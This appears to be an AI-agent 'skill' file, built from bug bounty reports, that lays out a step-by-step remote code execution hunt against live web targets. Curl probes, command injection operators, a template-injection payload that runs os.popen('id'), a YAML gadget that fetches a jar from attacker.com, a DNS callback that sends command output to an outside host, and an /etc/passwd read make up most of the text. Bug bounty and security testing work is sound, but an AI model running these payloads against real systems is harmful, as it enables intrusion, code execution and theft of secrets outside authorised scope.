---
name: hunt-rce
description: "Hunting skill for RCE vulnerabilities. Built from 67 public bug bounty reports. Use when hunting RCE on any target."
sources: github, hackerone_public
report_count: 87
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "URL patterns: /management-console/*, /admin/settings/*, /api/v*/exec, /api/v*/run, /webhook/*, /_internal/*, /import?url=, /render?template=, /preview?format="
  - "Tech stack signals: Node.js (Express), Ruby (Rails), Nginx ingress, YAML parsers (SnakeYAML, Psych), GitHub Enterprise"
  - "Frontend patterns: fetch() to exec endpoints, eval(userInput), new Function(userInput), document.write(unsafeData), javascript: URLs"
requires:
  - "Target serves executable contexts: shell commands, template engines, YAML parsers, file operations, or deserialization pipelines"
  - "User-controlled input reaches execution layer: configuration fields, form inputs, URL parameters, file uploads"
skip_if:
  - "Target is read-only HTML only (no POST/execution sinks)"
  - "All sensitive endpoints require auth and have proper Content-Type validation"
  - "No execution primitives in tech stack (no exec(), eval(), template engines, YAML loaders)"
related_skills:
  hunt-ssti: "Template injection leads to RCE when engine reaches exec()"
  hunt-file-upload: "File-write primitives become RCE when upload dir is web-served"
  hunt-ssrf: "SSRF can reach internal RCE endpoints"
  hunt-aspnet: "ViewState deserialization RCE class"
  security-arsenal: "Deserialization payload tree for RCE"

## GRAPH

### 1. IDENTIFY_EXECUTION_CONTEXT
type: probe
action: "Map execution contexts via URL patterns and tech stack"
run: |
  # Find endpoints that execute code
  curl -s "https://$TARGET/management-console" | grep -E "eval|exec|template|yaml|render"
  # Check Content-Type signals
  curl -sI "https://$TARGET/api/v1/exec" | grep -i "x-powered-by\|server"
pass: "Found exec endpoints with user-controlled input" → 2. VALIDATE_CONTENT_TYPE
fail: "No exec endpoints found" → 6. NOT_VULNERABLE
note: "Execution context is prerequisite for RCE"

### 2. VALIDATE_CONTENT_TYPE
type: detect
action: "Verify correct Content-Type for payload delivery"
run: |
  # If HTML form, use form-encoding
  curl -s -X POST -d "id" "https://$TARGET/login" -H "Content-Type: application/x-www-form-urlencoded"
  # If API, use JSON
  curl -s -X POST -d '{"cmd":"id"}' "https://$TARGET/api/exec" -H "Content-Type: application/json"
pass: "Correct Content-Type for target type" → 3. DELIVER_PAYLOAD
fail: "Wrong Content-Type causes false negative" → 6. NOT_VULNERABLE
note: "Content-Type mismatch gives false negative with no error indication"

### 3. DELIVER_PAYLOAD
type: probe
action: "Deliver command injection payload using appropriate operators"
run: |
  # Try common injection operators based on target type
  if curl -sI "https://$TARGET" | grep -i "x-www-form-urlencoded"; then
    # Form target - try semicolon injection
    curl -s -X POST -d "host=127.0.0.1;id" "https://$TARGET/$ENDPOINT" -H "Content-Type: application/x-www-form-urlencoded"
  else
    # JSON API target
    curl -s -X POST -d '{"host":"127.0.0.1;id"}' "https://$TARGET/$ENDPOINT" -H "Content-Type: application/json"
  fi
pass: "Command output appears in response body" → 4. CONFIRM_RCE
fail: "No output or error" → 5. TRY_ALTERNATIVE_PAYLOADS
note: "Semicolon is most common, try pipe, &&, $(), backtick in order"

### 4. CONFIRM_RCE
type: report
severity: Critical
action: "Confirm RCE via command output or OOB callback"
run: |
  # DNS callback confirmation
  curl -s "http://$(id | base64).INTERACTSH_URL/" || true
  # Or check for /etc/passwd read
  curl -s "https://$TARGET/etc/passwd" | grep -i "root"
pass: "Command output or file read confirmed" → 5. WRITE_FINDING
fail: "No confirmation" → 6. NOT_VULNERABLE
note: "OOB callback preferred for blind RCE"

### 5. WRITE_FINDING
type: report
severity: Critical
title: "RCE via {vector} on {endpoint}"
evidence:
  - "Command output or DNS callback confirmation"
  - "Payload delivery request/response showing injection"
  - "Target tech stack showing execution capability"
note: "Severity may be High if user-scope, Critical for infrastructure"

### 6. NOT_VULNERABLE
type: report
severity: none
action: "Target not vulnerable to RCE"

## PAYLOADS

### Command Injection Operators
```
value;id        ← Unix semicolon (most common)
value|id        ← pipe
value&&id       ← AND
value$(id)      ← subshell
value`id`       ← backtick
```

### Template Injection Polyglot
```
{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{ env "NOMAD_SECRET_ID" }}
```

### YAML Deserialization Gadgets
```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker.com/exploit.jar"]
  ]]
]
--- !ruby/object:Gem::Installer
  i: x
```

## VALIDATION

Before reporting, confirm ALL three:
1. Command output or OOB callback proves code execution on target server
2. Payload successfully bypassed input validation and reached execution context
3. Evidence shows the exact vector and confirms the vulnerability is not a false positive

False positives:
- Read-only pages with exec capabilities but no sensitive actions
- APIs that return command output but are properly scoped
- Content-Type mismatch causing false negatives (not false positives)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| RCE on management console | hunt-ato | Silent account takeover via console access |
| RCE on build infrastructure | supply-chain | Compromise of all downstream builds |
| RCE on Kubernetes API | cloud-native | Cluster-wide control and data exfiltration |
| RCE on GitHub Enterprise | enterprise | Source code theft and credential access |
| RCE via SSRF primitive | hunt-ssrf | Reach internal RCE from external trigger |
| RCE via deserialization | security-arsenal | Chain from any serialized input sink |

## REFERENCES

- hunt-ssti: Template engines that reach exec() become RCE
- hunt-file-upload: File-write primitives become RCE when upload dir is accessible
- hunt-ssrf: SSRF can reach internal RCE endpoints
- hunt-aspnet: ViewState deserialization RCE class
- security-arsenal: Deserialization payload tree for various languages
- triage-validation: Pre-severity gate for RCE confirmation